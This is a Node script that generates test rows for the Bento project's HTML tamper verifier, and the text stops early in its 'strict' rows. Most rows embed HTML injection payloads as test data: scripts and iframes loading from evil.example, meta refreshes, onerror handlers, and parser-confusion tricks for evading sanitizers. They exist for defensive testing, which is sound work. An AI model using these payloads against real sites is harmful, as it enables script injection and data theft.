#!/usr/bin/env node
// SPDX-License-Identifier: MIT
// Copyright (c) 2026 The Bento authors
// Generates home/fixtures/gate1/, the gate-1 conformance corpus (bento/connect
// K5): every host's verifier (JS, Swift, Kotlin, Rust) must reach the stated
// verdict on every row.
//
//   node scripts/gen-gate1-corpus.ts
//
// Every row DECLARES its expected verdict. The generator then checks the
// kernel's reference (kernel/src/gate1.ts) against each one and refuses to
// write the corpus if they disagree. The answers are the rules, not whatever
// the JS happens to do. The releases are small synthetic files with the real
// shape: code blocks, a loader, a preview with its remover. The history is
// signed with a THROWAWAY TEST key whose public half is in the corpus.
// Signatures are random, so regenerating changes those bytes but no verdict.

import { generateKeyPairSync, sign, createHash } from 'node:crypto'
import { mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { join, dirname } from 'node:path'
import { fileURLToPath } from 'node:url'
import { verifyServed, verifyServedHeld, verifyStrict, strictExpectedFrom, acceptHistory, type History, type Pins } from '../kernel/src/gate1.ts'

const OUT = join(dirname(fileURLToPath(import.meta.url)), '..', 'home/fixtures/gate1')
const S = 'scr' + 'ipt'
const hex = (s: string) => createHash('sha256').update(s, 'utf8').digest('hex')
const csp = (s: string) => `sha256-${createHash('sha256').update(s, 'utf8').digest('base64')}`

// --- the synthetic releases ---------------------------------------------------------
const REMOVER = "(function(){var a=document.querySelectorAll('[data-bento-preview]');for(var i=0;i<a.length;i++)a[i].remove()})()"
interface R { version: string; rt: string; css: string; loader: string; remover: string | null }
const RELEASES: R[] = [
  { version: '0.9.0', rt: 'RT0', css: 'CSS0', loader: 'load0()', remover: null }, // before previews
  { version: '1.0.0', rt: 'RT1', css: 'CSS1', loader: 'load1()', remover: REMOVER },
  { version: '1.1.0', rt: 'RT1', css: 'CSS1', loader: 'load2()', remover: REMOVER }, // shares 1.0.0's runtime
  { version: '1.2.0', rt: 'RT3', css: 'CSS3', loader: 'load3()', remover: REMOVER },
]
const file = (r: R, o: { title?: string; doc?: string; preview?: string | null } = {}) => {
  const preview = r.remover && o.preview !== null
    ? `<div data-bento-preview="1">${o.preview ?? '<p>Page one</p>'}</div><${S} data-bento-preview="1">${r.remover}</${S}>\n`
    : ''
  return '<!DOCTYPE html>\n<html lang="en"><head>\n<meta charset="UTF-8">\n' +
    `<title>${o.title ?? 'A deck'}</title>\n<style>body{margin:0}</style>\n` +
    `<${S} type="application/bento+json" id="bento-doc">${o.doc ?? '{"format":"bento/test","title":"A deck"}'}</${S}>\n` +
    `<${S} type="bento/deflate-b86" id="bento-rt-css" data-len="${r.css.length}">${r.css}</${S}>\n` +
    `<${S} type="bento/deflate-b86" id="bento-rt" data-len="${r.rt.length}">${r.rt}</${S}>\n` +
    `</head><body>\n${preview}<${S}>${r.loader}</${S}>\n</body></html>\n`
}
const pinsOf = (r: R): Pins => ({
  v: 1,
  blocks: { 'bento-rt': hex(r.rt), 'bento-rt-css': hex(r.css), loader: hex(r.loader), remover: r.remover ? hex(r.remover) : null },
  scriptSrc: r.remover ? [csp(r.loader), csp(r.remover)] : [csp(r.loader)],
})
const shaOf = (r: R) => hex(file(r, { preview: null }))
const history: History = {
  app: 'bento-test', v: 1,
  releases: [...RELEASES].reverse().map((r) => ({ version: r.version, sha256: shaOf(r), at: '2026-10-21T00:00:00.000Z', pins: pinsOf(r) })),
}

// --- served rows: does ONE release match EVERY block? -----------------------------
const [r09, r1, r11, r12] = RELEASES
const g = file(r1)
const head = (x: string) => g.replace('</head>', x + '</head>')
const body = (x: string) => g.replace('</body>', x + '</body>')
type Served = { name: string; html: string; verdict: 'genuine' | 'unknown'; release?: string; why: string }
const served: Served[] = [
  { name: 'genuine-1.0.0', html: g, verdict: 'genuine', release: '1.0.0', why: 'a genuine saved file' },
  { name: 'genuine-1.1.0-shared-runtime', html: file(r11), verdict: 'genuine', release: '1.1.0', why: 'shares 1.0.0\'s runtime; the loader tells them apart' },
  { name: 'genuine-1.2.0', html: file(r12), verdict: 'genuine', release: '1.2.0', why: 'a genuine saved file' },
  { name: 'genuine-0.9.0-no-remover', html: file(r09), verdict: 'genuine', release: '0.9.0', why: 'a release from before previews saves no remover' },
  { name: 'fresh-empty-doc', html: file(r1, { doc: '' }), verdict: 'genuine', release: '1.0.0', why: 'a fresh shell, as New writes it: an EMPTY document block, which names no app' },
  { name: 'genuine-1.0.0-shell', html: file(r1, { preview: null }), verdict: 'genuine', release: '1.0.0', why: 'the built shell itself: no preview yet' },
  { name: 'genuine-other-content', html: file(r1, { title: 'Other', doc: '{"format":"bento/test","title":"Other","slides":[{"x":"\\u003cb\\u003e"}]}', preview: '<h1 style="color:red">Other</h1>' }), verdict: 'genuine', release: '1.0.0', why: 'the document, title and inert preview vary freely' },
  // the grammar: only Bento's exact data types are inert
  { name: 'src-script', html: head(`<${S} src="https://evil.example/x.js"></${S}>`), verdict: 'unknown', why: 'any src= is executable, and never pinned' },
  { name: 'unknown-type', html: head(`<${S} type="text/x-template">x</${S}>`), verdict: 'unknown', why: 'an unknown type is executable' },
  { name: 'type-module', html: head(`<${S} type="module">x</${S}>`), verdict: 'unknown', why: 'module is executable' },
  { name: 'type-Module-case', html: head(`<${S} type="Module">x</${S}>`), verdict: 'unknown', why: 'module in any case is executable' },
  { name: 'type-text-JavaScript', html: head(`<${S} type="text/JavaScript">x</${S}>`), verdict: 'unknown', why: 'a JS type in mixed case is executable' },
  { name: 'data-type-other-case', html: g.replace('type="application/bento+json"', 'type="Application/Bento+JSON"'), verdict: 'unknown', why: 'the data allowlist is exact: another case is executable' },
  { name: 'lzma-b91-runtime-blocks', html: g.replace(/type="bento\/deflate-b86"/g, 'type="bento/lzma-b91"'), verdict: 'genuine', release: '1.0.0', why: 'bento/lzma-b91 is a data type: the runtime blocks of an lzma-packed shell are inert, and the pins hash their text whatever the type' },
  { name: 'lzma-b86-is-not-a-type', html: g.replace('type="bento/deflate-b86" id="bento-rt"', 'type="bento/lzma-b86" id="bento-rt"'), verdict: 'unknown', why: 'only the pairing that ships is on the allowlist: lzma over base86 is an unknown type, so it is executable' },
  { name: 'deflate-b91-is-not-a-type', html: g.replace('type="bento/deflate-b86" id="bento-rt"', 'type="bento/deflate-b91" id="bento-rt"'), verdict: 'unknown', why: 'deflate over base91 never shipped either' },
  { name: 'uppercase-SCRIPT', html: head('<SCRIPT>x</SCRIPT>'), verdict: 'unknown', why: 'an uppercase tag is still a script' },
  { name: 'nul-in-type-name', html: g.replace('type="bento/deflate-b86" id="bento-rt"', 'ty\u0000pe="bento/deflate-b86" id="bento-rt"'), verdict: 'unknown', why: 'a NUL makes it another attribute: the script has no type, so it runs' },
  { name: 'extra-plain-script', html: body(`<${S}>evil()</${S}>`), verdict: 'unknown', why: 'an executable script that is neither the loader nor the remover' },
  { name: 'loader-byte-changed', html: g.replace('load1()', 'load1( )'), verdict: 'unknown', why: 'the loader no longer matches its pin' },
  { name: 'runtime-byte-changed', html: g.replace('>RT1<', '>RT2<'), verdict: 'unknown', why: 'the runtime block no longer matches its pin' },
  { name: 'two-runtime-blocks', html: head(`<${S} type="bento/deflate-b86" id="bento-rt">RT1</${S}>`), verdict: 'unknown', why: 'exactly one block per id' },
  { name: 'loader-of-another-release', html: g.replace('load1()', 'load3()'), verdict: 'unknown', why: 'a partial match (1.0.0 runtime, 1.2.0 loader) is not a release' },
  // markup a genuine file never carries
  { name: 'iframe', html: body('<iframe src="https://evil.example/"></iframe>'), verdict: 'unknown', why: '<iframe>' },
  { name: 'object', html: body('<object data="x"></object>'), verdict: 'unknown', why: '<object>' },
  { name: 'embed', html: body('<embed src="x">'), verdict: 'unknown', why: '<embed>' },
  { name: 'base', html: head('<base href="https://evil.example/">'), verdict: 'unknown', why: '<base>' },
  { name: 'meta-refresh', html: head('<meta http-equiv="refresh" content="0;url=https://evil.example/">'), verdict: 'unknown', why: 'a <meta> refresh' },
  { name: 'meta-csp', html: head(`<meta http-equiv='Content-Security-Policy' content="script-src *">`), verdict: 'unknown', why: 'a <meta> CSP' },
  { name: 'on-attribute', html: g.replace('<body>', '<body onload="evil()">'), verdict: 'unknown', why: 'an on*= attribute' },
  { name: 'on-attribute-in-preview', html: g.replace('<p>Page one</p>', '<img src=x onerror="evil()">'), verdict: 'unknown', why: 'an on*= attribute inside the preview' },
  // scanner-split rows: every host's scanner must agree
  { name: 'script-in-comment-before-loader', html: g.replace('</head>', `<!-- <${S}>evil()</${S}> --></head>`), verdict: 'unknown', why: 'a comment holding a <script>' },
  { name: 'script-in-textarea', html: body(`<textarea><${S}>x</${S}></textarea>`), verdict: 'unknown', why: 'a <script> inside <textarea>' },
  { name: 'script-in-title', html: g.replace('<title>A deck</title>', `<title><${S}>x</${S}></title>`), verdict: 'unknown', why: 'a <script> inside <title>' },
  { name: 'script-in-style', html: g.replace('<style>body{margin:0}</style>', `<style>/* <${S}>x</${S}> */body{margin:0}</style>`), verdict: 'unknown', why: 'a <style> holding a <script>' },
  { name: 'doc-block-raw-lt', html: g.replace('"title":"A deck"}', '"title":"<b>"}'), verdict: 'unknown', why: 'a data block containing "<" (Bento always escapes it)' },
  { name: 'doc-block-double-escape', html: g.replace('"title":"A deck"}', `"title":"<!--<${S}>"}`), verdict: 'unknown', why: '"<!--<script" inside a data block' },
  // the attribute tokenizer (security and vault, #825): "/" separates attributes,
  // a quoted value ends one, and the FIRST duplicate wins, as a browser reads them
  { name: 'slash-before-js-type', html: head(`<${S} /type="text/javascript" type="application/bento+json">x</${S}>`), verdict: 'unknown', why: '"/" separates attributes: the browser reads the FIRST type, JavaScript, and runs it' },
  { name: 'slash-module-first', html: head(`<${S}/type="module" type="application/bento+json">x</${S}>`), verdict: 'unknown', why: '"/" right after the tag name: the first type is module, and it runs' },
  { name: 'duplicate-type-js-first', html: head(`<${S} type="text/javascript" type="application/bento+json">x</${S}>`), verdict: 'unknown', why: 'the FIRST duplicate wins: JavaScript' },
  { name: 'no-separator-after-quoted', html: head(`<${S} type="text/javascript"type="application/bento+json">x</${S}>`), verdict: 'unknown', why: 'a quoted value ends the attribute with no separator: two types, the first JavaScript' },
  { name: 'form-feed-js-type', html: head(`<${S}\ftype="text/javascript">x</${S}>`), verdict: 'unknown', why: 'form feed is a separator: a JavaScript type' },
  { name: 'equals-without-value', html: head(`<${S} type=>x</${S}>`), verdict: 'unknown', why: 'type= with no value is the empty type, which runs' },
  { name: 'leading-equals-name', html: head(`<${S} =type="application/bento+json">x</${S}>`), verdict: 'unknown', why: 'an attribute NAMED "=type" is not type: the script has no type, so it runs' },
  { name: 'entity-encoded-module', html: head(`<${S} type="&#x6d;odule">x</${S}>`), verdict: 'unknown', why: 'a browser decodes the type to "module"' },
  // character references in the attributes gate 1 judges (security ruling 998, K1): a
  // browser decodes them before it compares, so "&#114;efresh" IS a refresh
  { name: 'meta-refresh-decimal-ref', html: head('<meta http-equiv="&#114;efresh" content="0;url=https://evil.example/">'), verdict: 'unknown', why: 'a browser decodes &#114; to "r": a <meta> refresh (it navigates before the remover, JS on or off)' },
  { name: 'meta-refresh-hex-ref', html: head('<meta http-equiv="&#x52;efresh" content="0;url=https://evil.example/">'), verdict: 'unknown', why: '&#x52; is "R": a <meta> refresh' },
  { name: 'meta-csp-decimal-ref', html: head('<meta http-equiv="&#99;ontent-security-policy" content="script-src *">'), verdict: 'unknown', why: '&#99; is "c": a <meta> CSP' },
  { name: 'meta-tab-ref-refresh', html: head('<meta http-equiv="&Tab;refresh" content="0;url=https://evil.example/">'), verdict: 'unknown', why: 'a named reference in an http-equiv: Bento writes no "&" there, so any is refused' },
  // getElementById matches an element of any kind by its id, character references
  // decoded: exactly one element may carry each code id (and bento-doc)
  { name: 'div-decoy-runtime-id', html: g.replace(`<${S} type="bento/deflate-b86" id="bento-rt"`, `<div id="bento-rt" hidden>RT9</div><${S} type="bento/deflate-b86" id="bento-rt"`), verdict: 'unknown', why: 'a second element carrying the code id: exactly one may' },
  { name: 'data-block-charref-id', html: g.replace(`<${S} type="bento/deflate-b86" id="bento-rt"`, `<${S} type="bento/deflate-b86" id="bento&#45;rt">RT9</${S}><${S} type="bento/deflate-b86" id="bento-rt"`), verdict: 'unknown', why: 'id="bento&#45;rt" decodes to the code id: a second element carrying it' },
  { name: 'charref-id-no-semicolon', html: g.replace(`<${S} type="bento/deflate-b86" id="bento-rt"`, `<${S} type="bento/deflate-b86" id="bento&#45rt">RT9</${S}><${S} type="bento/deflate-b86" id="bento-rt"`), verdict: 'unknown', why: 'a numeric reference needs no ";": &#45rt is "-rt"' },
  { name: 'template-hex-ref-css-id', html: g.replace(`<${S} type="bento/deflate-b86" id="bento-rt-css"`, `<template id="bento&#x2D;rt&#45;css">CSS9</template><${S} type="bento/deflate-b86" id="bento-rt-css"`), verdict: 'unknown', why: 'a <template> whose decoded id is bento-rt-css: a second element carrying it' },
  { name: 'svg-decoy-after-block', html: body('<svg width="0" height="0"><g id="bento-rt"></g></svg>'), verdict: 'unknown', why: 'exactly one element anywhere may carry a code id, wherever the second one sits' },
  { name: 'second-doc-block-charref', html: g.replace(`<${S} type="application/bento+json" id="bento-doc">`, `<${S} type="application/bento+json" id="bento&#45;doc">{"format":"bento/test","title":"B"}</${S}><${S} type="application/bento+json" id="bento-doc">`), verdict: 'unknown', why: 'two elements carry the decoded id bento-doc: the runtime and a host could read different documents' },
  { name: 'div-carrying-doc-id', html: body('<div id="bento-doc"></div>'), verdict: 'unknown', why: 'a second element carrying the id bento-doc: exactly one may' },
  // markup that reaches the network or sends what a person types: no genuine file
  // carries any (measured across every shell and save, 2026-11-29)
  { name: 'form', html: body('<form action="https://evil.example/"><input name="q"></form>'), verdict: 'unknown', why: 'a <form>: Bento writes none' },
  { name: 'ping-on-link', html: body('<a href="#top" ping="https://evil.example/">x</a>'), verdict: 'unknown', why: 'a ping= attribute: a request on click' },
  { name: 'ping-on-area', html: body('<map name="m"><area href="#top" ping="https://evil.example/"></map>'), verdict: 'unknown', why: 'ping= on any element' },
  { name: 'svg-use-external', html: body('<svg width="0" height="0"><use href="https://evil.example/s.svg#a"></use></svg>'), verdict: 'unknown', why: 'an svg <use> loading another document' },
  { name: 'svg-use-xlink-external', html: body('<svg width="0" height="0"><use xlink:href="//evil.example/s.svg#a"/></svg>'), verdict: 'unknown', why: 'xlink:href counts as href' },
  { name: 'svg-image-external', html: body('<svg width="0" height="0"><image href="https://evil.example/p.png"/></svg>'), verdict: 'unknown', why: 'an svg <image> loading a remote picture' },
  { name: 'svg-use-charref-scheme', html: body('<svg width="0" height="0"><use href="&#104;ttps://evil.example/s.svg#a"/></svg>'), verdict: 'unknown', why: 'references decoded: still https' },
  { name: 'svg-use-fragment', html: body('<svg width="0" height="0"><symbol id="s"></symbol><use href="#s"/></svg>'), verdict: 'genuine', release: '1.0.0', why: 'a <use> of this document\'s own symbol' },
  { name: 'svg-use-charref-fragment', html: body('<svg width="0" height="0"><symbol id="s"></symbol><use href=" &#35;s"/></svg>'), verdict: 'genuine', release: '1.0.0', why: '" &#35;s" is "#s" to a browser: references decoded, whitespace trimmed' },
  { name: 'svg-use-nul-before-fragment', html: body('<svg width="0" height="0"><symbol id="s"></symbol><use href="\u0000#s"/></svg>'), verdict: 'unknown', why: 'the tokenizer makes a raw NUL U+FFFD, which a URL does not trim: a document-relative fetch, not "#s"' },
  { name: 'svg-image-nul-before-data', html: body('<svg width="0" height="0"><image href="\u0000data:image/png;base64,AAAA"/></svg>'), verdict: 'unknown', why: 'a raw NUL before data: is U+FFFD to the URL parser: not a data: URL' },
  { name: 'svg-use-c0-before-fragment', html: body('<svg width="0" height="0"><symbol id="s"></symbol><use href="\u0001#s"/></svg>'), verdict: 'genuine', release: '1.0.0', why: 'a C0 control other than NUL is trimmed by the URL parser: still "#s"' },
  { name: 'svg-feimage-external', html: body('<svg width="0" height="0"><filter id="f"><feImage href="https://evil.example/p.png"/></filter></svg>'), verdict: 'unknown', why: 'an svg <feImage> loading a remote picture: the same shape as <image>' },
  { name: 'svg-feimage-fragment', html: body('<svg width="0" height="0"><g id="g"></g><filter id="f"><feImage href="#g"/></filter></svg>'), verdict: 'genuine', release: '1.0.0', why: 'an <feImage> of this document\'s own element' },
  { name: 'svg-image-data', html: body('<svg width="0" height="0"><image href="data:image/png;base64,AAAA"/></svg>'), verdict: 'genuine', release: '1.0.0', why: 'a data: picture loads nothing' },
  { name: 'link-stylesheet', html: head('<link rel="stylesheet" href="https://evil.example/x.css">'), verdict: 'unknown', why: 'a <link> stylesheet' },
  { name: 'link-stylesheet-data', html: head('<link rel="stylesheet" href="data:text/css,a{}">'), verdict: 'unknown', why: 'only an icon may be a <link>, even with a data: href' },
  { name: 'link-prefetch', html: head('<link rel="prefetch" href="https://evil.example/">'), verdict: 'unknown', why: 'a <link> prefetch' },
  { name: 'link-icon-remote', html: head('<link rel="icon" href="https://evil.example/i.png">'), verdict: 'unknown', why: 'an icon from the network' },
  { name: 'link-icon-data', html: head('<link rel="icon" href="data:image/svg+xml,%3Csvg%3E%3C/svg%3E">'), verdict: 'genuine', release: '1.0.0', why: 'the data: favicon slides writes' },
  { name: 'link-icon-data-case', html: head('<link rel="ICON" href="DATA:image/svg+xml,%3Csvg%3E%3C/svg%3E">'), verdict: 'genuine', release: '1.0.0', why: 'rel and the scheme compare ASCII case-insensitively, as a browser does' },
  // a raw U+0000 anywhere: Bento writes none (measured across every shell and save),
  // and every tag a UTF-16 misreading of a file could hide carries one
  { name: 'nul-in-text', html: body('<p>a\u0000b</p>'), verdict: 'unknown', why: 'a raw NUL in text' },
  { name: 'nul-in-doc-block', html: g.replace('"title":"A deck"}', '"title":"A\u0000deck"}'), verdict: 'unknown', why: 'a raw NUL inside the document block' },
  { name: 'nul-in-comment', html: body('<!-- a\u0000b -->'), verdict: 'unknown', why: 'a raw NUL inside a comment' },
  { name: 'nul-escaped-in-doc', html: g.replace('"title":"A deck"}', '"title":"A\\u0000deck"}'), verdict: 'genuine', release: '1.0.0', why: 'the six characters \\u0000 (how Bento\'s JSON writes a NUL) are not a NUL' },
  { name: 'nul-reference-in-text', html: body('<p>a&#0;b</p>'), verdict: 'genuine', release: '1.0.0', why: '&#0; in text is a reference, not a raw NUL (a browser shows U+FFFD)' },
  { name: 'ampersand-id-not-code', html: body('<p id="R&amp;D">x</p>'), verdict: 'genuine', release: '1.0.0', why: 'an ordinary id with a character reference still opens: only a code id is counted' },
  { name: 'named-ref-id-not-code', html: body('<p id="bento&hyphen;rt">x</p>'), verdict: 'genuine', release: '1.0.0', why: '&hyphen; is U+2010, not "-": no named reference decodes to a code id\'s characters' },
  { name: 'overflow-ref-id-not-code', html: body('<p id="bento&#99999999999;rt">x</p>'), verdict: 'genuine', release: '1.0.0', why: 'a numeric reference past U+10FFFF is U+FFFD: not a code id' },
  { name: 'doc-block-slash-duplicate', html: g.replace(`<${S} type="application/bento+json" id="bento-doc">`, `<${S} /type="text/javascript" type="application/bento+json" id="bento-doc">`), verdict: 'unknown', why: 'the doc block opened with a JavaScript type first: it runs (home-android)' },
  { name: 'slash-in-data-tag', html: g.replace(`<${S} type="bento/deflate-b86" id="bento-rt"`, `<${S}/type="bento/deflate-b86" id="bento-rt"`), verdict: 'unknown', why: 'Bento never writes "/" in a script tag: refused outright, whatever it means' },
  { name: 'form-feed-separators', html: g.replace(`<${S} type="bento/deflate-b86" id="bento-rt"`, `<${S}\ftype="bento/deflate-b86"\fid="bento-rt"`), verdict: 'genuine', release: '1.0.0', why: 'form feed between attributes is whitespace: the same block' },
  { name: 'src-with-loader-body', html: g.replace(`<${S}>load1()</${S}>`, `<${S} src="https://example.invalid/x.js">load1()</${S}>`), verdict: 'unknown', why: 'the browser runs the src and ignores the body: the genuine loader text is no excuse (home-android)' },
  // tags glued together (home-ios, found by a WebKit oracle): a tag name runs to
  // whitespace, "/" or ">", so "<meta<style>" is ONE tag and what follows is real
  { name: 'meta-glued-style', html: g.replace('<meta charset="UTF-8">', `<meta<style><${S}>window.pwned=3</${S}></style> charset="UTF-8">`), verdict: 'unknown', why: '"<meta<style>" is one tag: the script after it is real and runs' },
  { name: 'p-glued-script', html: body(`<p<${S}>x</${S}>`), verdict: 'unknown', why: 'a start tag named "p<script": Bento writes only plain names' },
  { name: 'div-glued-style', html: body('<div<style>a{}</style>'), verdict: 'unknown', why: 'a start tag named "div<style"' },
  { name: 'a-glued-comment', html: body('<a<!-- x -->'), verdict: 'unknown', why: 'a start tag named "a<!--"' },
  { name: 'empty-comment-then-script', html: body(`<!--><${S}>window.pwned=4</${S}>`), verdict: 'unknown', why: '"<!-->" is a whole comment: the script after it is real' },
  { name: 'empty-comment-alone', html: body('<!--><!---><p>after</p>'), verdict: 'genuine', release: '1.0.0', why: '"<!-->" and "<!--->" end at once: nothing after them is swallowed' },
  // END tags are tokenized like start tags, quoted attribute values and all: in
  // `</p a="><b c='">` the tag ends at the SECOND ">", so the script after it runs.
  // Skipping an end tag to its first ">" read `<b c='">'<script>` as one tag.
  { name: 'endtag-quoted-gt', html: body(`</p a="><b c='">'<${S}>window.pwned=5</${S}>'>`), verdict: 'unknown', why: 'the end tag ends at its second ">": the script after it is real and runs' },
  { name: 'endtag-attribute', html: body('<p>x</p class="x">'), verdict: 'unknown', why: 'an end tag carrying attributes: a browser drops them, but they move where the tag ends, and Bento writes none' },
  { name: 'endtag-on-pinned-script', html: g.replace(/<\/script>/, '</script a=">">'), verdict: 'unknown', why: 'an attribute on a pinned script\'s END tag: the block text is unchanged, and still refused' },
  { name: 'endtag-glued-name', html: body('<p>x</p<b>'), verdict: 'unknown', why: 'an end tag named "p<b"' },
  { name: 'endtag-empty', html: body('<p>x</>y</p>'), verdict: 'genuine', release: '1.0.0', why: '"</>" is ignored entirely: nothing after it is swallowed' },
  // the browser's reading must WIN in the genuine direction too (home-desktop):
  // a walk that ends raw text at any "</name", or doesn't know "<!-->", would
  // wrongly refuse these, and no unknown row could tell
  { name: 'empty-comment-in-paragraph', html: body('<p><!--></p><p>after</p>'), verdict: 'genuine', release: '1.0.0', why: '"<!-->" ends at once: the paragraph after it is markup, not comment' },
  // "</stylex>" doesn't end a style, but these are refused all the same: inside
  // <svg> the <b onclick> would be a real element (see the foreign-content rows)
  { name: 'style-false-close', html: body('<style>a{}</stylex><b onclick=x></style>'), verdict: 'unknown', why: '"</stylex>" doesn\'t end the style, and the <b onclick> is style text in HTML, but an element inside <svg>: markup in a <style> is refused' },
  { name: 'title-false-close', html: body('<title>t</titlex><b onclick=x></title>'), verdict: 'unknown', why: '"</titlex>" doesn\'t end the title, and the <b onclick> is title text in HTML, but an element inside <svg>: markup in a <title> is refused' },
  // foreign content: inside <svg> or <math>, <style>, <title> and <textarea> are
  // NOT text. The tokenizer reads tags in them, <title> is an HTML integration
  // point, and <img>, <meta>, <iframe>... break out of a <style>. A token walk
  // can't tell which context it is in, so any "<" before a letter, "!", "/" or
  // "?" in those three is refused in every context; any other "<" is text.
  { name: 'svg-title-iframe', html: body('<svg width="0" height="0"><title><iframe src="https://evil.example/"></iframe></title></svg>'), verdict: 'unknown', why: 'inside <svg>, <title> holds HTML: the <iframe> is real and loads' },
  { name: 'svg-title-img-onerror', html: body('<svg width="0" height="0"><title><img src="x" onerror="evil()"></title></svg>'), verdict: 'unknown', why: 'inside <svg>, <title> holds HTML: the <img onerror> is real' },
  { name: 'svg-style-meta-refresh', html: body('<svg><style><meta http-equiv="refresh" content="0;url=https://evil.example/"></style></svg>'), verdict: 'unknown', why: 'inside <svg>, <meta> breaks out of <style>: a real refresh' },
  { name: 'svg-style-img-onerror', html: body('<svg><style><img src="x" onerror="evil()"></style></svg>'), verdict: 'unknown', why: 'inside <svg>, <img> breaks out of <style>: a real handler' },
  { name: 'svg-style-embed', html: body('<svg><style><embed src="https://evil.example/"></style></svg>'), verdict: 'unknown', why: 'inside <svg>, <embed> breaks out of <style>' },
  { name: 'svg-style-uppercase-img', html: body('<svg><style><IMG src="x" onerror="evil()"></style></svg>'), verdict: 'unknown', why: 'tag names fold case: <IMG> breaks out of <style> inside <svg> too' },
  { name: 'math-textarea-img', html: body('<math><textarea><img src="x" onerror="evil()"></textarea></math>'), verdict: 'unknown', why: 'inside <math>, <textarea> holds tags: <img> breaks out' },
  { name: 'svg-style-comment', html: body('<svg><style><!--x--></style></svg>'), verdict: 'unknown', why: '"<!" in a <style>: a comment or CDATA inside <svg>' },
  { name: 'svg-style-end-tag', html: body('<svg><style>a{}</p></style></svg>'), verdict: 'unknown', why: '"</" and a letter in a <style>: an end tag inside <svg>' },
  { name: 'title-processing-instruction', html: g.replace('<title>A deck</title>', '<title>A <?x?> deck</title>'), verdict: 'unknown', why: '"<?" in a <title>: a bogus comment inside <svg>' },
  { name: 'title-tag-outside-svg', html: g.replace('<title>A deck</title>', '<title>A <b>deck</b></title>'), verdict: 'unknown', why: 'markup in a <title> is refused even where it is text: the walk does not track <svg> context, and Bento escapes "<" in a title' },
  { name: 'style-lt-not-markup', html: g.replace('<style>body{margin:0}</style>', '<style>body{margin:0}/* a < b, <3, <= */</style>'), verdict: 'genuine', release: '1.0.0', why: 'a "<" before a space, a digit or "=" starts no markup in any context: still text' },
  { name: 'title-lt-not-markup', html: g.replace('<title>A deck</title>', '<title>A < B <3</title>'), verdict: 'genuine', release: '1.0.0', why: 'a "<" before a space or a digit starts no markup in any context' },
  { name: 'svg-title-text', html: body('<svg width="0" height="0"><title>A chart</title><style>.a{fill:red}</style></svg>'), verdict: 'genuine', release: '1.0.0', why: 'an <svg> whose <title> and <style> hold only text' },
  // comments end as the tokenizer ends them: at "-->" or "--!>", whichever is
  // first. And where a "<!--" starts no comment (raw text, CDATA), refuse the
  // container: Bento writes none of them
  { name: 'comment-bang-end-iframe', html: body('<!-- a --!><iframe src="https://evil.example/"></iframe><!-- b -->'), verdict: 'unknown', why: '"--!>" ends a comment: the <iframe> after it is real' },
  { name: 'comment-bang-end-text', html: body('<!-- a --!><p>after</p>'), verdict: 'genuine', release: '1.0.0', why: '"--!>" ends a comment: the paragraph after it is markup, and harmless' },
  { name: 'comment-bang-not-end', html: body('<!-- a --! b --><p>after</p>'), verdict: 'genuine', release: '1.0.0', why: '"--!" without ">" does not end a comment' },
  { name: 'xmp-comment-iframe', html: body('<xmp><!--</xmp><iframe src="https://evil.example/"></iframe>--></xmp>'), verdict: 'unknown', why: '<xmp> is raw text: its "<!--" starts no comment, and the <iframe> is real' },
  { name: 'noembed-comment-iframe', html: body('<noembed><!--</noembed><iframe src="https://evil.example/"></iframe>--></noembed>'), verdict: 'unknown', why: '<noembed> is raw text' },
  { name: 'noframes-comment-iframe', html: body('<noframes><!--</noframes><iframe src="https://evil.example/"></iframe>--></noframes>'), verdict: 'unknown', why: '<noframes> is raw text' },
  { name: 'noscript-comment-iframe', html: body('<noscript><!--</noscript><iframe src="https://evil.example/"></iframe>--></noscript>'), verdict: 'unknown', why: '<noscript> is raw text when scripting is on' },
  { name: 'noscript-alone', html: body('<noscript><p>x</p></noscript>'), verdict: 'unknown', why: 'Bento writes no <noscript>: refused outright' },
  { name: 'plaintext', html: body('<plaintext>x'), verdict: 'unknown', why: 'Bento writes no <plaintext>: everything after it is text' },
  { name: 'svg-cdata-comment', html: body('<svg><![CDATA[><!--]]><p><iframe src="https://evil.example/"></iframe>--></svg>'), verdict: 'unknown', why: 'CDATA inside <svg> ends at "]]>", not at the first ">": the "<!--" after it is not a comment' },
  { name: 'cdata-in-html', html: body('<![CDATA[x]]>'), verdict: 'unknown', why: 'a "<!" that is neither a comment nor the doctype' },
  { name: 'doctype-lower-case', html: g.replace('<!DOCTYPE html>', '<!doctype html>'), verdict: 'genuine', release: '1.0.0', why: 'the doctype in any case' },
  // the case fold must not change length (home-desktop): toLowerCase() makes 'İ' two units
  { name: 'case-fold-breakout', html: body('<p>' + 'İ'.repeat(20) + `</p><style>a{}</style><${S}>window.pwned=1</${S}>`), verdict: 'unknown', why: 'a length-changing case fold would skip this script entirely' },
  { name: 'genuine-length-changing-text', html: file(r1, { title: 'İstanbul ı ß ﬃ Σ', doc: '{"format":"bento/test","title":"İstanbul ı ß ﬃ ΣΑΣ İİİİ"}', preview: '<p>İİİİ ß ﬃ Σ</p>' }), verdict: 'genuine', release: '1.0.0', why: "a genuine document in Turkish (and ß, ﬃ, Σ) is still genuine" },
  { name: 'single-quoted-attributes', html: g.replace(/type="bento\/deflate-b86"/g, "type='bento/deflate-b86'"), verdict: 'genuine', release: '1.0.0', why: 'single-quoted attributes parse the same' },
  { name: 'unquoted-attributes', html: g.replace(/type="bento\/deflate-b86"/g, 'type=bento/deflate-b86'), verdict: 'genuine', release: '1.0.0', why: 'unquoted attributes parse the same' },
  { name: 'close-tag-with-space', html: g.replace(`>RT1</${S}>`, `>RT1</${S} >`), verdict: 'genuine', release: '1.0.0', why: '"</script >" closes a block like "</script>"' },
  { name: 'tabs-and-newlines-in-tag', html: g.replace(`<${S} type="bento/deflate-b86" id="bento-rt"`, `<${S}\ttype="bento/deflate-b86"\nid="bento-rt"`), verdict: 'genuine', release: '1.0.0', why: 'whitespace between attributes is whitespace' },
]

// --- strict rows: the file:// fallback (security §15: both genuine saves pass, all 16 tampers refuse)
const save1 = file(r1)
const save2 = file(r1, { title: 'Second', doc: '{"format":"bento/test","title":"Second"}', preview: '<h2>Second deck</h2>' })
const expected = strictExpectedFrom(save1)
type Strict = { name: string; html: string; ok: boolean; why: string }
const at = (h: string, find: string, put: string) => { if (!h.includes(find)) throw new Error(`strict row: ${find} not found`); return h.replace(find, put) }
const strict: Strict[] = [
  { name: 'genuine-save1', html: save1, ok: true, why: 'a genuine save' },
  { name: 'genuine-save2', html: save2, ok: true, why: 'another genuine save: doc, title and preview differ' },
